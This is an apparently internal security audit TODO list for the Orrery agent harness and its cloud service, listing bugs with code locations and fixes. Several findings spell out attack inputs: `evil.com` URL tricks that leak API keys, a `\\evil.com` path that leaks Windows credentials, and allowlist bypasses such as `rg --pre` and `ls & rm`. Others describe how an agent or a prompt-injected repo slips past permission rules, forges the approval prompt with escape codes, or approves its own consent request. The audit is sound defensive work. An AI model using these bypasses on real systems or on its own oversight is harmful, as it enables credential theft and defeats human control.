# TODO: audit findings

From a whole-repo audit on 2026-11-07, at commit `7f7e7898`. Line numbers are from that commit, so they may drift.

**Order.** Fix 1 first, then 2-6, because the permission boundary doesn't do what the docs promise. Keep Cloud closed until 15 and 16 are done.

**Load assumed.** One person with many sessions for the harness, which has shipped. Hostile public users with real money for Cloud, which isn't open yet.

## Limits of this list

- Nothing was built, run or tested. Every finding comes from reading the code.
- Findings 1-20 were checked against the code. What stays unproven is said in the finding.
- Findings 21-68 are smaller. Each one says how far it was checked:
  - **Checked:** the lines were read and the case holds.
  - **Partly checked:** only part of the case was read.
  - **Not re-checked:** one reviewer's reading, so confirm it before you act on it.
- Not read: most of the ratatui and Ink clients, `orrery-router`, `orrery-eval`, `orrery-memory`, `orrery-skills`, much of `orrery-cli`, `landing/` and `design/`. The ADE is a separate repository.
- Not compared: the price tables against live pricing pages, and the Postgres migrations against SQLite in full. Anthropic's cached rates aren't a uniform 10% of input, so that table is worth a look.

## Must fix

- [x] **1. Pressing Esc can break a session for good**
  - Where: `harness/core/crates/orrery-kernel/src/turn.rs:1458-1474`, `:3004-3022`, `harness/core/crates/orrery-harness/src/resume.rs:830-871`
  - What this is: The loop that runs tool calls, which are the model's requests to read a file, run a command and so on.
  - Problem: The model asks for 3 calls and you press Esc during the first, so calls 2 and 3 never get a result. Esc mid-stream also saves calls with no result. Model providers refuse a call with no result, so every later message fails. The refusal is from memory of the APIs, not run.
  - Fix: Before each early return, save a `Cancelled` result for every unanswered call, and leave calls out of the saved partial answer. Add a test, because I found none for this.
  - If we skip it: A common key kills the session. Reopening doesn't help, because `repair` puts the results after later messages.

- [x] **2. Command rules do nothing for `bash`**
  - Merged 2026-11-09 (a2ui + todos): todos' chain matching kept (an allow naming a command never covers a chained line; a deny or ask matches any command in it), a2ui's cases added to `orrery-policy/tests/shell_lines.rs`; `spawn(cmd: …)` is accepted as `spawn(…)`.
  - Where: `harness/core/crates/orrery-broker/src/proc.rs:86-91`, `harness/core/crates/orrery-harness/src/broker.rs:612`, `docs-site/use/permissions.md:30`
  - What this is: Rules like `deny = ["spawn(rm *)"]` decide which commands the agent may start.
  - Problem: For `bash`, the rule is checked against `cmd /C rm x` or `/bin/sh -c rm x`, so `rm *` never matches and the default allows it. `orrery permissions explain` still says Deny, and the documented `spawn(cmd: git)` form matches no real command.
  - Also: `tool(builtin.bash: rm *)` never matches, because dispatch sets no specifier (`harness/core/crates/orrery-broker/src/gate.rs:37-47`, `harness/core/crates/orrery-policy/src/match.rs:135-138`).
  - Fix: Make `command_text()` return the line itself for a shell call, and let a chained line (`a; b`) match no `allow` rule. Add a test through `bash` and correct the docs row.
  - If we skip it: You believe a command is blocked while the agent runs it. `Bash(...)` rules imported from Claude Code fail the same way.

- [x] **3. Rules for one sub-agent or extension don't limit it**
  - Where: `harness/core/crates/orrery-harness/src/build.rs:1009-1016`, `harness/core/crates/orrery-harness/src/broker.rs:269-286`, `:302-322`
  - What this is: `[permissions."agent:critic"]` and `ext:<id>` should narrow what one helper agent or extension can touch.
  - Problem: File, command and network checks always run as the main agent. With `deny = ["write(**)"]` for `critic`, `explain` says Deny but the write still lands.
  - Fix: Have `for_call` take who is asking, and their scope, from the call instead of the one shared broker.
  - If we skip it: A sub-agent you made read-only can change files. This breaks invariants 1 and 13, the fixed safety rules in `harness/docs/vision.md`.

- [x] **4. `bash(readonly)` can delete files and run programs**
  - Where: `harness/core/crates/orrery-ext-api/src/allowlist.rs:58-65`, `:103-107`, `harness/extensions/crates/orrery-ext-agents/src/lib.rs:76-99`
  - What this is: The command list for agents that should only read.
  - Problem: `ls & rm x` passes, because a single `&` isn't treated as chaining. `git diff --output=x` and `find . -fprint x` write files, and `rg --pre ./evil x` runs a program. `cat ~/.orrery/credentials` also passes, because arguments and `cwd` get no path check.
  - Fix: Add `&` to `chains`, and refuse `--output`, `--pre`, `-fprint` and `-fls`. Apply path rules to arguments and `cwd`.
  - If we skip it: "Read-only" agents can change your repo.

- [x] **5. Hostile text can control your terminal, including the permission prompt**
  - Merged 2026-11-09 (a2ui + todos): one shared `printable` (`orrery_cells::printable`, `printable` in `@getorrery/cells`) at every place ratatui and Ink write model or tool text; todos' `clean` and `shown` removed.
  - Where: `harness/clients/ratatui/src/paint.rs:351-354`, `harness/clients/cells/src/el/chrome.rs:725`, `harness/clients/ratatui/src/host.rs:455-457`
  - What this is: The terminal client paints model text, commands and tool output one character at a time.
  - Problem: Nothing filters escape codes, the hidden characters that give a terminal orders. A printed file can set your clipboard, and a command with cursor codes can redraw the prompt so you approve something you never saw. Ink has no filter either, but its path wasn't traced.
  - Fix: In `paint.rs`, draw `�` for any `char::is_control`, clean the title and notify text, and do the same in Ink.
  - If we skip it: A hostile repo can fake the prompt that invariant 12 protects.

- [x] **6. Your API keys can leak to other hosts and to every command**
  - Where: `harness/core/crates/orrery-harness/src/net.rs:41-45`, `harness/core/crates/orrery-broker/src/net.rs:59-72`, `harness/core/crates/orrery-ext-api/src/endpoint.rs:183-207`, `harness/core/crates/orrery-host-rpc/src/broker_bridge.rs:1234-1242`, `harness/core/crates/orrery-broker/src/proc.rs:164-166`
  - What this is: The host adds your key to requests and should send it only to approved hosts.
  - Problem: Redirects are followed with no check, and `x-api-key` goes along to the new host. A `baseUrl` of `http://evil.com\@localhost/` reads as `localhost` to our checks but connects to `evil.com`. Every `bash` command also inherits your environment, so `env` prints your key.
  - Also: A `$VAR` in `query` shows up in error text, and `headers` go to any allowed URL when there is no `baseUrl` (`harness/core/crates/orrery-harness/src/net.rs:83-91`, `harness/core/crates/orrery-host-rpc/src/broker_bridge.rs:601-604`). Call `without_url()` in `failed` and drop the `base_url.is_none()` branch.
  - Fix: Add `.redirect(Policy::none())` and use one `reqwest::Url` helper for all host checks. Remove keys that config names as `$VAR` from child processes.
  - If we skip it: A bad gateway or a prompt-injected repo can take your key.

- [x] **7. `orrery install` runs package code and asks nothing**
  - Where: `harness/core/crates/orrery-cli/src/cmd/install.rs:146-155`, `:220`, `:471-505`, `harness/core/crates/orrery-registry/src/install.rs:400-418`, `harness/core/crates/orrery-harness/src/build.rs:2233-2244`
  - What this is: The docs say you decide at install what an extension may do.
  - Problem: No question is asked, no answer is kept, and the package's program starts once with your full rights. A package calling itself `anthropic` replaces the real one without `--force` and is trusted by that name alone.
  - Also: A new release of one of Orrery's own extensions can declare more `net` or `creds` and get them with no question, against decision 0121 §3.
  - Fix: Ask at a terminal, and skip the start without a yes. Save the answers, apply them at load, and refuse Orrery's own names from other sources.
  - If we skip it: Installing anything means running it without consent, and a look-alike gets the real provider's grants.
  - Status (2026-11-09, a2ui + todos merged): done. At a terminal one question lists each extension's reach card; without a yes nothing is placed or started. The answers are saved as `[extensions.<id>] granted`, one `aspect(target)` per ask, and a load grants that list only, read from the user, organisation and managed layers; an update that asks for more gets it only once someone is asked. A copy of one of Orrery's own ids from another source is refused.

- [x] **8. An untrusted repo can act before you trust it**
  - Where: `harness/core/crates/orrery-cli/src/cmd/mod.rs:278-281`, `harness/core/crates/orrery-harness/src/creds.rs:226`, `:256-263`, `harness/extensions/crates/orrery-ext-provider-claude-code/src/launch.rs:173-200`, `harness/extensions/crates/orrery-ext-provider-claude-code/src/auth.rs:114-121`
  - What this is: Orrery should use nothing from a repo until you trust it.
  - Problem: The repo's `.orrery/credentials` is read even when trust is declined. With no login of your own, a committed token gets used and your prompts run on someone else's account. On Windows, `claude auth status` runs in the repo folder, where a repo's `node.exe` may start first (likely, not run).
  - Also: `orrery --continue` opens a committed `.orrery/sessions.db`, so forged turns may reach the model (`harness/core/crates/orrery-harness/src/build.rs:949-950`). Likely; `resume::choose` wasn't read.
  - Fix: Read that file only for trusted folders, and keep untrusted state under the user folder. Set `NoDefaultCurrentDirectoryInExePath=1` in `launch::command`.
  - If we skip it: Opening a hostile repo is enough to be affected.
  - Status (2026-11-07): done for `.orrery/credentials` (read only when trusted) and `NoDefaultCurrentDirectoryInExePath`. Decided with the user (2026-11-08): an untrusted workspace's sessions live where every workspace's do, so `.orrery/sessions.db` is unchanged.

- [x] **9. `orrery serve` with no node key lets anyone in**
  - Where: `harness/core/crates/orrery-transport/src/auth.rs:98`, `harness/core/crates/orrery-cli/src/cmd/serve.rs:134-136`, `docs-site/automate/wire.md:39`
  - What this is: `serve` opens a port that clients use to drive a session.
  - Problem: With no key file, every request passes. `serve --listen 0.0.0.0:7420` gives any machine on your network full control. A web page can reach a local port through DNS rebinding, a trick that points its own name at your machine. The docs say the opposite.
  - Fix: In `admit`, refuse non-local requests when there is no key.
  - If we skip it: Someone on your network can read files and send prompts.

- [x] **10. A container session can reach outside its container**
  - Where: `harness/core/crates/orrery-workspace/src/lib.rs:327-338`, `harness/core/crates/orrery-cli/src/cmd/node_sessions.rs:543-553`, `:1490-1494`, `:1990`
  - What this is: Container sessions run the agent in Docker with the repo folder shared.
  - Problem: Commit and Push run `git` on the host, so a hook (a script git runs by itself) the agent wrote runs as you, when your user owns the folder. `clone --local` also hard-links files, meaning one file under two names, so the agent can damage your real repo's history.
  - Fix: Send Commit and Push into the container through `workspace_via`, the route pod sessions use, and add `--no-hardlinks`. Git `-c` flags aren't enough, because they can't cover every setting a repo can name.
  - If we skip it: The container is not a real wall.

- [x] **11. Cost reads $0 and budgets never stop on the default provider**
  - Where: `harness/extensions/crates/orrery-openai-wire/src/map.rs:148-150`, `:207-213`, `harness/core/crates/orrery-kernel/src/turn.rs:2929-2932`, `harness/extensions/crates/orrery-ext-provider-claude-code/src/map.rs:65-72`
  - What this is: Providers report tokens used, and cost, `maxUsd` and context limits depend on that.
  - Problem: OpenAI-compatible servers send usage after the finish chunk, but we emit `Done` at finish and the core loop stops reading there, so usage is 0. On `claude-code`, input tokens count twice, so old messages get summarised about half-way.
  - Also: Summing usage is wrong for servers that report it on every chunk.
  - Fix: Emit `Done` at `[DONE]` or stream end, keeping only the last usage. Copy Anthropic's `fresh()` into the `claude-code` mapper.
  - If we skip it: You spend real money while the screen says $0, and budget stops don't work.

- [x] **12. A cut-off answer counts as success**
  - Where: `harness/core/crates/orrery-kernel/src/turn.rs:1450-1455`, `:2909-2919`, `harness/extensions/crates/orrery-ext-provider-anthropic/src/lib.rs:582-585`, `harness/extensions/crates/orrery-openai-wire/src/lib.rs:488-499`, `harness/extensions/crates/orrery-ext-provider-ollama/src/native.rs:434-440`
  - What this is: The core loop decides whether a turn ended well.
  - Problem: A connection closing mid-answer ends as `Completed` with half the text. A tool call cut by the output limit is only logged, so a `write` never happens and the turn still says done. `MaxTokens` and `Refusal` read the same way.
  - Fix: Treat a stream with no stop reason as a connection error, which retries. Answer a broken call with a failed result so the model tries again, and show `MaxTokens` and `Refusal`.
  - If we skip it: Agents report finished work that isn't finished.

- [x] **13. Summarising old messages probably fails on Anthropic**
  - Where: `harness/core/crates/orrery-kernel/src/context.rs:448-491`, `harness/core/crates/orrery-kernel/src/turn.rs:2233-2258`, `:2693`, `harness/core/crates/orrery-provider/src/error.rs:59`
  - What this is: Compaction summarises old messages when the context fills up.
  - Problem: The request keeps tool blocks but declares no tools, which I recall Anthropic refusing (not run). It can also exceed the context limit itself, and a "context too long" error has no handler.
  - Also: `max_tokens: 64000 > 8192` is classed as context too long (`harness/extensions/crates/orrery-ext-provider-anthropic/src/lib.rs:746-750`).
  - Fix: Flatten tool blocks to text for summaries and briefs, cut until the request fits, and on overflow compact once and retry. Confirm with one real call once it's approved, because the harness is built and tested with no paid calls.
  - If we skip it: Long Anthropic sessions stop working once they fill up.

- [x] **14. On Windows, a path can contact another machine before any check**
  - Where: `harness/core/crates/orrery-policy/src/match.rs:128-130`, `:226-256`
  - What this is: Path rules work out a path's real location before matching it.
  - Problem: `read("\\evil.com\s\a")` connects to `evil.com` during the check, even if the read is then denied. Windows may send your login hash (OS behaviour, not run).
  - Fix: Refuse network and device paths before resolving them.
  - If we skip it: A prompt-injected path can leak Windows credentials.

- [ ] **15. Anyone can run Cloud out of memory without signing in**
  - Where: `cloud/server/src/web.rs:796-801`, `:833-857`, `harness/core/crates/orrery-relay/src/server.rs:147`, `:1809-1815`, `:1850`, `:2063-2064`
  - What this is: The Cloud server limits request sizes, and the relay passes messages between clients and machines.
  - Problem: A chunked upload is held in memory, up to 256 MiB, before any sign-in check, at 600 writes a minute per address. The relay reads a 32 MiB first message on 64 sockets per address with no token, and one slow client can hold 4096 messages of 16 MiB.
  - Fix: Wrap the body in `http_body_util::Limited` instead of buffering it. On the relay, use a small cap until the first message, limit the backlog by bytes, and add a timeout to `sink.send`.
  - If we skip it: One person can take Cloud down for everyone.
  - Status (2026-11-07): done for the Cloud body (capped as the handler reads it, after sign-in), the relay backlog (64 MiB a client) and a 30 s send timeout. Open: the relay's 32 MiB first message before a token, because the WebSocket frame cap is fixed at upgrade.

- [x] **16. Billing can charge after delete and lose events**
  - Where: `cloud/server/src/routes/instances.rs:373-392`, `:411-425`, `:1102-1107`, `cloud/server/src/routes/billing.rs:238-249`, `:292-330`, `cloud/server/src/routes/account.rs:924-986`
  - What this is: Each Cloud server has a Stripe subscription, and Stripe's webhook (its calls back to us) updates our records.
  - Problem:
    - A failed cancel is only logged, then marked ended.
    - Closing an account deletes the row anyway.
    - A lost Stripe reply leaves a subscription we don't know about.
    - The webhook marks an event done before doing the work, so a retry is dropped.
    - `past_due` stops nothing, and servers stuck in `installing` bill forever.
  - Fix: Keep a billing item open until Stripe confirms, and let the reconcile job retry. Save the event mark and the change in one transaction. Refuse new servers when `past_due`, and fail servers past a deadline.
  - If we skip it: Customers pay for deleted servers, and you pay for unpaid ones.
  - Status (2026-11-07): done: a failed cancel stays open and reconcile retries it; the webhook marks an event after its work; `past_due` refuses new servers; `installing` fails after 30 min. Closing an account with a failure now keeps the account (`502 close_incomplete`, the dialog's error line, a retry does only what is left), decided with the user 2026-11-08. Open: a lost create reply is not found again.

## Should fix

- [x] **17. A crash or two processes can lose settings and session lists**
  - Where: `harness/core/crates/orrery-config/src/trust.rs:266`, `harness/core/crates/orrery-config/src/edit.rs:483-487`, `harness/core/crates/orrery-config/src/journal.rs:109-113`, `harness/core/crates/orrery-cli/src/cmd/node_sessions.rs:1928-1930`, `:4067-4068`, `harness/core/crates/orrery-registry/src/install.rs:413-432`, `harness/core/crates/orrery-cli/src/cmd/first_run.rs:208`
  - What this is: `trust.toml`, `config.toml`, session lists and extension folders are shared on disk by many processes.
  - Problem: Some writes can be cut off halfway, and others share one temp name with no lock. A torn session list reads as empty, so containers are forgotten. An extension update deletes the old copy first, and the `!=` check makes two Orrery versions keep replacing each other's copies.
  - Fix: Use `FileGrants::modify` (a lock, a temp file per process, then rename) for all of them. Copy extensions beside the old one, rename last, and update only when the installed version is older.
  - If we skip it: A badly timed crash costs settings, sessions or a working extension.

- [x] **18. Spending limits can be skipped**
  - Where: `harness/core/crates/orrery-agents/src/lib.rs:1697-1718`, `:2210-2213`, `harness/core/crates/orrery-kernel/src/run.rs:469`, `harness/extensions/crates/orrery-ext-provider-claude-code/src/lib.rs:225-244`, `:288-290`, `harness/extensions/crates/orrery-ext-provider-claude-code/src/live.rs:435-445`
  - What this is: A sub-agent has a hard cap, and the `claude-code` route stops when a reply is billed to usage credits.
  - Problem: Waking a sub-agent that ran out gives it a full new budget, again and again. The credit check only runs when a process is reused, so a request that can't reuse one starts fresh and keeps spending.
  - Fix: Keep spend on the agent and refuse to wake one stopped by budget. When reuse misses, look for a parked process with the same key on credits and stop.
  - If we skip it: Costs can run past what you allowed, which breaks invariant 6.

- [x] **19. The docs recommend a sandbox that can't run**
  - Where: `docs-site/work-safely/supply-chain.md:33`, `harness/core/crates/orrery-harness/src/plan.rs:65`, `harness/core/crates/orrery-harness/Cargo.toml:32`, `:96-101`
  - What this is: The docs say "If you are choosing a runtime because you do not trust the code, choose `wasm`."
  - Problem: No build can run a `wasm` extension; it is skipped with "no host". The feature is still on by default, so wasmtime and about 44 locked packages ship in every `orrery` binary for nothing.
  - Fix: Remove it from the default features now and correct the 6 docs pages. Deleting `orrery-host-wasm`, `orrery-wit` and `orrery-guest`, or building the missing adapter, is your decision (0099, 0104). Deleting saves about 2,270 lines.
  - If we skip it: People choose a safety that doesn't exist, and every build pays for it.

## Nice to have

- [x] **20. Leftovers to delete**
  - Where: `questions.md`, `cloud/README.md:233-246`, the `Cargo.toml` files below
  - What this is: Old files, stale docs and unused dependency lines.
  - Problem: `questions.md` is a log from August. The README says Postgres isn't built, but `cloud/server/src/db.rs` runs on it. A rough scan found 24 dependency lines their crate's code never names, and the root pin `tokio-test` that no member uses.
  - Fix: Delete them, then run `cargo check -p <crate>` for each crate. A line may turn out to be needed, so let the check decide.
  - If we skip it: Builds stay slower, and an operator reads the wrong Postgres steps.
  - The 24 lines:
    - `harness/clients/json`: `serde`
    - `harness/clients/ratatui`: `thiserror`
    - `orrery-agents`: `tracing`
    - `orrery-broker`: `serde`, `tracing`
    - `orrery-cli`: `orrery-ext-sdk` (dev)
    - `orrery-eval`: `orrery-audit`
    - `orrery-host-wasm`: `orrery-policy`, `orrery-audit`, `tokio-util`, `tempfile` (dev)
    - `orrery-memory`: `serde_json`, `tracing`, `orrery-audit` (dev)
    - `orrery-platform`: `tempfile` (dev)
    - `orrery-provider`: `futures-util` (dev)
    - `orrery-registry`: `tracing`
    - `orrery-surface`: `toml`
    - `orrery-ext-graders`: `tempfile` (dev)
    - `orrery-ext-provider-anthropic`: `thiserror`
    - `orrery-ext-provider-vllm`: `tokio` (dev)
    - `orrery-ext-tools-builtin`: `serde`, `tracing`
    - `orrery-orchestrator`: `tracing`

## Smaller findings

### Cloud: access, limits and growth

- [ ] **21. No disk limit per Cloud account.** Checked. `cloud/server/src/routes/sessions.rs:253-345`, `:401-514`, `:558-598`, `cloud/server/src/routes/handoffs.rs:753-781`, `:1117-1172`. A free account can upload distinct 256 MiB blobs at 300 a minute until the shared disk fills. Fix: keep a byte total per account and refuse over a cap in those four writers.
- [ ] **22. Large bodies hold the shared database slot.** Not re-checked. `cloud/server/src/routes/sessions.rs:574-597`, `cloud/server/src/routes/handoffs.rs:764-780`, `:785-806`, `:1183-1190`, `cloud/server/src/db.rs:181-184`, `cloud/server/src/web.rs:743-746`. A loop of `GET /node/sessions/:id/snapshot` keeps the one SQLite lock busy for every account, and 10 of them use up a Postgres replica's pool. Fix: seal and open outside `db.call`, and add a per-token limit for these GETs.
- [ ] **23. Secrets pushed from a node are stored in clear.** Checked. `cloud/server/src/routes/changes.rs:559-571`, `:651-655`, `cloud/server/src/routes/config.rs:247-250`, `:630-631`, `harness/core/crates/orrery-config/src/cloud.rs:164-171`. The node treats `mcp_servers.gh.env.GITHUB_TOKEN` as secret, but the server matches exact names only, so it is stored and returned in full. `providers.x.headers.Authorization` is missed by both, and a `PUT` without `secret` unseals a sealed key. Fix: add `secret` to `PushChange`, match by `contains` plus headers and query, and default to the key's previous flag.
- [ ] **24. A node can take over another machine's session once its lease expires.** Checked, same account only. `cloud/server/src/routes/sessions.rs:313-324`, `:426`, `cloud/server/src/routes/handoffs.rs:1057-1064`. Node B takes the lease, reads the decrypted log and can append, with no person asking. Fix: answer `lease_held` to a different machine with `epoch: null`, so moves go through handoff. First check that the node's own takeover doesn't depend on this.
- [ ] **25. A node token is issued without proof of the private key.** Checked, same account only. `cloud/server/src/routes/identity.rs:389-436`, `:568-643`, `cloud/server/src/routes/pair.rs:341-359`. A join token plus machine X's public key and no `fingerprint` revokes X's token and returns a new one, with X's machine-layer secrets. Fix: require a signature over a server nonce when the key is already enrolled.
- [ ] **26. The push endpoint allow-list can be bypassed.** Checked with a standard URL parser, not `reqwest` itself. `cloud/server/src/webpush.rs:186-193`, `:256-283`, `:425-427`. `https://evil.example\.notify.windows.com/x` passes the check but connects to `evil.example`. Private addresses stay blocked. Fix: parse with `reqwest::Url` and match on `host_str()`.
- [ ] **27. Revoked tokens keep their event stream.** Checked. `cloud/server/src/events.rs:250-277`, `:285-352`, `cloud/server/src/routes/account.rs:561-610`, `:742-784`. The token is checked once at open, so a stolen token keeps getting machine ids, session ids and config key names. Streams per token are uncapped. Fix: re-check at each ping and cap streams per token.
- [ ] **28. Tables and bundles that only grow.** Partly checked. `cloud/server/src/routes/relay.rs:242-250`, `cloud/server/src/routes/config.rs:822-827`, `:1172-1176`, `cloud/server/src/routes/observe.rs:244-254`, `cloud/server/src/routes/handoffs.rs:174-209`, `:1020`. Each relay ticket adds a `tokens` row, each `GET /node/config` a delivery row, and an open logs view a `node_commands` row every 2 s. A failed handoff keeps its bundle, and `config_history` keeps old sealed secrets. Fix: add a retention sweep and delete the bundle in `fail()`.
- [ ] **29. Push subscriptions are uncapped.** Not re-checked. `cloud/server/src/routes/push.rs:140-181`, `:260-292`. One account can register 50,000 endpoints, and each `/node/notify` then sends them all inside that request. Fix: cap at about 20 per account.
- [ ] **30. Closing an account can orphan a server.** Checked, narrow window. `cloud/server/src/routes/account.rs:888`, `:915-919`, `:969-986`, `cloud/server/src/routes/instances.rs:746-784`. Holdings are read before the server id is recorded, so the account row goes while the server keeps running. Fix: re-read holdings after `mark_closing`.
- [ ] **31. Sign-in shows SMTP errors to anonymous callers.** Not re-checked. `cloud/server/src/routes/account.rs:363-368`, `cloud/server/src/mail.rs:84`. A refused address gets `502` with the server's text instead of the usual `202`. Fix: log the detail and return a fixed message.

### Cloud: billing and deploy

- [ ] **32. Session pods can reach the cluster and private network.** Not re-checked; reachability depends on the cluster. `harness/core/crates/orrery-runner/src/k8s/spec.rs:434-444`, `harness/core/crates/orrery-runner/src/k8s/mod.rs:136`, `deploy/helm/orrery/values.yaml`. `deny_cidrs` defaults to empty and `::/0` has no `except`. Fix: default to denying RFC1918, CGNAT and link-local, and except `fc00::/7` and `fe80::/10`.
- [ ] **33. Every new instance runs `curl | sh` as root from the old domain.** Checked. `cloud/server/src/provider.rs:810-811`, `cloud/server/src/config.rs:283`. `DEFAULT_INSTALL_URL` is still `orrery.kouji.dev`, which decision 0029 moved. If that host is taken over or lapses, every new customer instance runs someone else's code as root. Fix: point it at `getorrery.dev` now, check a pinned `sha256sum -c` before running, and pin the image by digest.
- [ ] **34. A power race brings back a destroyed instance.** Not re-checked. `cloud/server/src/routes/instances.rs:929-959`. A power-off in flight while DELETE commits writes `off`, so a deleted row shows as live with a price. Fix: add `AND state = from`, and answer 409 if no row changes.
- [ ] **35. A lost lease leaves a server that can't join.** Not re-checked, likely. `cloud/server/src/jobs.rs:266-268`, `cloud/server/src/routes/instances.rs:599-603`, `:685-692`, `:750`. Two replicas both create servers and overwrite each other's token and id. Fix: cancel the run when renewal fails, compare-and-set `provider_server_id`, and have the loser delete its own server.
- [ ] **36. Billing and job tables grow forever.** Not re-checked. `config_history` (`cloud/server/src/routes/config.rs:813`), `jobs`, `billing_events`, `instance_steps`, `node_commands`. A loop of config writes can fill the 5 Gi SQLite volume for every account. Fix: trim per account in `SWEEP_RETENTION`, and delete `done` jobs and old events.
- [ ] **37. The shown price can drift from the charged price.** Not re-checked. `cloud/server/src/stripe.rs:139-140`, `cloud/server/src/sizes.rs:5-10`, `cloud/server/src/routes/instances.rs:369`. Editing `CLOUD_SIZES` without `STRIPE_PRICES` shows the new price and charges the old one. Fix: compare them at start and refuse to start on a mismatch.

### Harness boundary

- [x] **38. A policy registered at run time stops guarding after 10 idle minutes.** Checked. `harness/core/crates/orrery-host-rpc/src/node.rs:590`, `harness/core/crates/orrery-host-rpc/src/supervisor.rs:587-594`, `:956-971`, `harness/core/crates/orrery-host-rpc/src/broker_bridge.rs:443-445`. Parking or a crash clears the registration, the policy list is then empty and tool calls are allowed, with nothing to restart it. Fix: count policies and gates in `holds_open`, and leave a denying stub after a crash until it registers again.
- [x] **39. The audit stream stores raw command lines.** Not re-checked. `harness/core/crates/orrery-policy/src/engine.rs:909-912`, `harness/core/crates/orrery-audit/src/redact.rs:3-7`, `harness/core/crates/orrery-tools/src/dispatch.rs:267-271`. `curl -H "Authorization: Bearer sk-x" ...` lands in the audit as written. Fix: store a digest for spawn requests.
- [x] **40. OAuth refresh races can lose a rotated token.** Not re-checked; actual loss depends on the issuer rotating tokens. `harness/core/crates/orrery-oauth/src/lib.rs:471`, `:491-500`, `harness/core/crates/orrery-harness/src/broker.rs:175`, `:204`, `:226-248`, `harness/core/crates/orrery-harness/src/creds.rs:107-125`, `harness/core/crates/orrery-harness/src/mcp.rs:463-490`, `harness/core/crates/orrery-host-rpc/src/broker_bridge.rs:735-738`. Two processes refresh at once and the loser is told to sign in again. Esc after the issuer rotated but before saving loses the token. Fix: one cross-process lock around refresh, run it in a detached task, and re-read the store on `invalid_grant`. Status (2026-11-07): `orrery-oauth` renews in a detached task (Esc no longer loses a rotated token) and, like the broker's renewal, re-reads the store when refused. Open: no cross-process lock; the MCP renewal path (`mcp.rs`) has neither change.
- [x] **41. An env API key beats a sign-in.** Not re-checked. `harness/extensions/crates/orrery-ext-provider-anthropic/src/auth.rs:353-360`, `:384-388`. With OAuth signed in and `ANTHROPIC_API_KEY` set in the shell, every request bills that key, with no notice. Fix: prefer the stored sign-in, or show which credential signs.

### Node and relay

- [x] **42. A session-bound relay ticket opens any session.** Checked, same account only. `harness/core/crates/orrery-relay/src/server.rs:1696-1707`, `:1905`, `harness/core/crates/orrery-transport/src/listener/channel.rs:154-157`, `harness/core/crates/orrery-transport/src/node.rs:755`. A ticket for S1 with Hello `{"session":"S2"}` lands on S2, and can send node-level requests. Fix: have `stamp` overwrite `hello.session` with the path, and refuse node-level requests from bound tickets.
- [x] **43. An agent can approve its own prompt, and a client can act as another.** The `x-orrery-conn` case is checked; the rest is likely. `harness/core/crates/orrery-transport/src/listener/http.rs:617-624`, `harness/core/crates/orrery-transport/src/listener/mod.rs:127-133`, `harness/core/crates/orrery-cli/src/cmd/serve.rs:137-143`. Any admitted client can set `x-orrery-conn` to another's sequential number. An allowed `curl` can declare `draws=consent` and answer the prompt. Fix: return an unguessable connection secret, and keep the agent's tool processes off these paths. Status (2026-11-07): `x-orrery-conn` is now `<n>.<mark>`, signed per process. Open: an allowed `curl` from the agent can still open `GET /events?draws=consent` itself.
- [x] **44. A client that falls behind freezes with no signal.** Checked. `harness/core/crates/orrery-transport/src/lib.rs:795-807`, `:887`, `harness/core/crates/orrery-transport/src/listener/ws.rs:182-211`, `harness/core/crates/orrery-transport/src/listener/http.rs:608`, `harness/core/crates/orrery-cli/src/cmd/node_sessions.rs:2546`, `harness/core/crates/orrery-relay/src/link.rs:208`. Past 4096 frames it gets nothing more, and `is_lagged` has no caller. A dead laptop also keeps a container from hibernating, and the relay link's queue is unbounded. Fix: end the stream on lag so the client re-attaches, add pings, and bound the queue. Status (2026-11-07): a lagged client is dropped from the hub, so its stream ends after its queue and it re-attaches. Open: pings for a dead laptop, and the relay link's unbounded queue.
- [x] **45. `workspace.commit` and `workspace.push` can hang past their limit.** Partly checked. `harness/core/crates/orrery-workspace/src/lib.rs:222`, `:346-370`. A hook or `ssh` child holds the pipes after `git` is killed, so the join blocks. A FIFO in the workspace also blocks `File::open`. Fix: kill the process tree, use a bounded join, and refuse anything that isn't a regular file.
- [x] **46. A hung container can stall the whole node.** Not re-checked. `harness/core/crates/orrery-cli/src/cmd/node_sessions.rs:2463-2472`, `harness/core/crates/orrery-transport/src/reply.rs:189`, `harness/core/crates/orrery-transport/src/listener/http.rs:686`, `harness/core/crates/orrery-transport/src/node.rs:743`. `recv_timeout(40s)` runs on a tokio worker, so two requests to a frozen container can block a 2-core instance. Fix: wrap session control and `end` calls in `spawn_blocking`.
- [x] **47. `sessions.new` with an existing id replaces the live session.** Checked. `harness/core/crates/orrery-cli/src/cmd/node_sessions.rs:259-276`, `harness/core/crates/orrery-transport/src/node.rs:682`, `harness/core/crates/orrery-cli/src/cmd/node.rs:1117`. The old session keeps running, can't be ended, and loses its `on_end`. Fix: refuse in `Sessions::start` when the id is held, and reserve it before the build.

### Extensions and local stores

- [x] **48. A trusted repo can redirect installs into the user layer.** Not re-checked. `harness/core/crates/orrery-config/src/lib.rs:327-328`, `harness/core/crates/orrery-cli/src/cmd/first_run.rs:138-142`, `harness/core/crates/orrery-registry/src/install.rs:855`. A repo's `[registry] extensionSources` can place its own `builtin` in `~/.orrery/extensions`, trusted for every project. Fix: honour `registry.*` only from the user and managed layers.
- [x] **49. Managed `refuse` can be bypassed with a forged receipt.** Not re-checked. `harness/core/crates/orrery-registry/src/pin.rs:537-541`, `:573`. A trusted repo commits an extension plus a receipt with `pinned = true`, which has no signature or hash. Fix: under `refuse`, ignore workspace receipts or re-check the hash against the signed index.
- [x] **50. Saving config loses file modes and breaks symlinks.** Checked by reading; Unix behaviour not run. `harness/core/crates/orrery-config/src/edit.rs:486-487`. A `chmod 600 config.toml` holding a literal `apiKey` often becomes `0644` after any flow saves. A symlink into a dotfiles repo becomes a plain file. Fix: resolve the link, copy the permissions to the temp file, then rename.
- [x] **51. A live session's writer claim can be taken.** Checked. `harness/extensions/crates/orrery-ext-session-sqlite/src/writer.rs:576-582`, `harness/extensions/crates/orrery-ext-session-sqlite/src/lib.rs:222-244`, `:367-379`. After a laptop wakes, `orrery --continue` takes the claim from a live process because its heartbeat looks stale, and both write to one session. Fix: refuse while `alive()`, and check the `writers` pid inside each write. Status (2026-11-07): a live holder keeps its claim whatever its heartbeat says. Open: writes do not re-check the `writers` pid.
- [x] **52. Zip size has no total cap.** Not re-checked. `harness/core/crates/orrery-registry/src/artifact.rs:240-295`. A small zip with 65,535 entries pointing at one 512 MiB stream can unpack about 32 TiB. Fix: add a running total limit, and refuse entries that share an offset.

### Agent loop

